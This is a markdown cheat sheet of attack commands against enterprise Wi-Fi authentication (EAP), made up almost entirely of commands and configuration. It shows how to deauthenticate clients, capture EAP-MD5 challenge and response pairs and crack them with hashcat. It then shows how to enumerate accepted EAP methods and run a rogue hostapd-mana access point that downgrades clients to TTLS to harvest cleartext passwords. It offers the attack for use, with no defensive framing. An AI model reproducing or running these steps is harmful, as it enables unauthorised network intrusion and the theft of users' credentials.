# EAP Weaknesses and Misconfigurations

## EAP-MD5 

### 1) Start the capture

    sudo airodump-ng -c CHANNEL_NUM --bssid TARGET_NETWORK_MAC -w md5 wlan0mon

### 2) Transmit deauthentication frames to target station (run this a few times if necessary)

    sudo aireplay-ng -0 4 -a TARGET_MAC -c TARGET_CLIENT_MAC wlan0mon

### 3) Read the exchange

    sudo tshark -r md5-01.cap -Y eap -T fields -e wlan.sa -e eap.code -e eap.type -e eap.identity

### 4) Extract the challenge and the response

    sudo tshark -r md5-01.cap -Y 'eap.type==4' -T fields -e eap.code -e eap.id -e eap.md5.value

### 5) Copy the response and the challenge from the capture without any changes (convert decimal to hexadecimal due to hashcat accepting hex and tshark generates dec)

    cat > md5.hashes <<EOF
    HASH_1:HASH_2:HEX_ID
    EOF

### 6) Crack hashes

    hashcat -m 4800 md5.hashes /home/user/wordlists/wifi-passwords.txt

## Enumerate accepted EAP Methods

Tool: https://github.com/blackarrowsec/EAP_buster

    sudo EAP_buster.sh TARGET_NETWORK_NAME 'DOMAIN\Administrator' wlan1

## Downgrade to a cleartext method

### 1) Monitor packets from a specific channel

Check for a name in the Probes column with no access point broadcasting.

    sudo airodump-ng -c TARGET_CHANNEL_NUM wlan0mon

### 2) Offer the weaker method (Create an EAP user file that offers TTLS and nothing else)

Create directory

    mkdir -p /tmp/downgrade && cd /tmp/downgrade

Gather certificate files

    sudo cp /home/user/ca.crt /home/user/server.crt /home/user/server.key .
    sudo cp /etc/hostapd-wpe/certs/dh dh.pem

Create mana.conf file

    interface=wlan1
    ssid=CorpNet-Mobile
    channel=44
    hw_mode=a
    wpa=2
    wpa_key_mgmt=WPA-EAP
    rsn_pairwise=CCMP
    ieee8021x=1
    eap_server=1
    eap_user_file=/tmp/downgrade/eap_user
    ca_cert=/tmp/downgrade/ca.crt
    server_cert=/tmp/downgrade/server.crt
    private_key=/tmp/downgrade/server.key
    dh_file=/tmp/downgrade/dh.pem
    mana_wpe=1
    mana_credout=/tmp/downgrade/creds.txt

Then,

    printf '*\tTTLS\n' > eap_user
    cat eap_user

### 3) Reset interface

    sudo ip link set wlan1 down
    sudo iw dev wlan1 set type managed
    sudo ip link set wlan1 up

### 4) Start rogue and wait for client to arrive

    sudo /usr/bin/hostapd /tmp/downgrade/mana.conf

Enjoy your cleartext password!
